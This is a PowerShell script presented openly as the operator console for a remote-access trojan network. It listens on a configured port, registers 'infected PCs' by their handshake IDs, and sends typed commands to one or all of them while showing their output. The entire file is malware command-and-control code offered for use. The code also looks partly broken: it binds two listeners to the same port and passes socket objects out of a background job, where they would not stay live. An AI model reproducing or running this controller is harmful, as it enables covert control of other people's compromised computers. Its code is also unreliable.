# operator.ps1 - Control panel for the RAT network
# Run this on your PC to connect to all infected PCs

Write-Host @"
╔════════════════════════════════════════╗
║           RAT OPERATOR PANEL           ║
║   Press Ctrl+C to exit                 ║
╚════════════════════════════════════════╝

"@

# Load config
$config = Get-Content "$PSScriptRoot\config.json" | ConvertFrom-Json
$listenPort = $config.port

# Start listener
$listener = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Any, $listenPort)
$listener.Start()
Write-Host "Listening on port $listenPort..."
Write-Host "Waiting for connections...`n"

# Store active clients
$clients = @{}

# Accept connections in background
$acceptJob = Start-Job -ScriptBlock {
    param($port)
    $lst = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Any, $port)
    $lst.Start()
    while ($true) {
        $client = $lst.AcceptTcpClient()
        $stream = $client.GetStream()
        $reader = New-Object System.IO.StreamReader($stream)
        $handshake = $reader.ReadLine()
        [PSCustomObject]@{
            Client = $client
            Stream = $stream
            Reader = $reader
            HostId = $handshake.Replace("CONNECT:", "")
        }
    }
} -ArgumentList $listenPort

# Main command loop
try {
    while ($true) {
        # Collect new clients
        $newClients = Receive-Job -Job $acceptJob -Keep
        foreach ($c in $newClients) {
            if ($c -and $c.HostId) {
                $clients[$c.HostId] = $c
                Write-Host "[+] New connection: $($c.HostId)"
            }
        }

        if ($clients.Count -eq 0) {
            Write-Host "`nNo clients connected. Waiting..." -NoNewline
            Start-Sleep -Seconds 2
            continue
        }

        # Show menu
        Write-Host "`n--- Connected hosts ---"
        $i = 1
        foreach ($hostId in $clients.Keys) {
            Write-Host "  $i. $hostId"
            $i++
        }
        Write-Host "  A. All hosts"
        Write-Host "  Q. Quit"

        $choice = Read-Host "`nSelect host"

        if ($choice -eq "Q") { break }

        $selectedHosts = @()
        if ($choice -eq "A") {
            $selectedHosts = $clients.Values
        } elseif ($choice -match '^\d+$' -and $choice -le $clients.Count) {
            $selectedHosts = @($clients.Values[$choice - 1])
        } else {
            continue
        }

        # Command input
        $cmd = Read-Host "RAT> "

        foreach ($h in $selectedHosts) {
            try {
                $writer = New-Object System.IO.StreamWriter($h.Stream)
                $writer.WriteLine($cmd)
                $writer.Flush()

                # Read response with timeout
                $h.Stream.ReadTimeout = 5000
                $response = $h.Reader.ReadLine()
                Write-Host "[$($h.HostId)] $response"
            } catch {
                Write-Host "[$($h.HostId)] Error: $_"
                # Remove dead client
                $clients.Remove($h.HostId) | Out-Null
            }
        }
    }
} finally {
    $listener.Stop()
    Stop-Job $acceptJob
    Remove-Job $acceptJob
    Write-Host "`nGoodbye!"
}